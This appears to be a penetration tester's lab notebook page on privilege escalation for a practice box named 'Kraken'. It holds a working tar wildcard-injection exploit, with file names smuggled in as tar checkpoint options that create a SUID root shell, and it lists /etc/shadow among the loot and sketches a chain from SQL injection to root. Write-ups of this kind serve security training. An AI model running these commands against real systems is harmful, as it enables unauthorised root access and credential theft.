---
tags:
  - box
  - privesc
target: 10.10.11.42
status: done
---
Back to [[Kraken - foothold]]. Next: [[Kraken - findings]].

## Enumeration

- [x] `sudo -l`
- [x] SUID binaries
- [x] Cron jobs
- [?] Kernel version (probably not needed)

```bash
sudo -l
```

```text
User svc_backup may run the following commands on kraken:
    (root) NOPASSWD: /opt/backup.sh
```

```bash
#!/bin/bash
# /opt/backup.sh
cd /var/www/kraken/uploads
tar czf /root/backups/uploads.tgz *
```

> [!vuln] Wildcard injection in a root backup script #high
> `tar` runs as root on `*` in a folder that `www-data` can write. File names become `tar` options.

## Exploit

> [!exploit] tar checkpoint actions
> ```bash
> cd /var/www/kraken/uploads
> echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > run.sh
> touch -- '--checkpoint=1' '--checkpoint-action=exec=sh run.sh'
> sudo /opt/backup.sh
> /tmp/rootbash -p
> ```

> [!flag] root.txt
> `c41e07...` in `/root/root.txt`

> [!loot] Loot
> - `/root/backups/` with every previous backup
> - `/etc/shadow` for the report (hashes only, not cracked)

## Attack path

```mermaid
flowchart LR
    A[SQLi in /login] --> B[Admin panel]
    B --> C[PHP upload]
    C --> D((www-data))
    D --> E[config.php creds]
    E --> F((svc_backup))
    F --> G[sudo backup.sh]
    G --> H((root))
```

#privesc
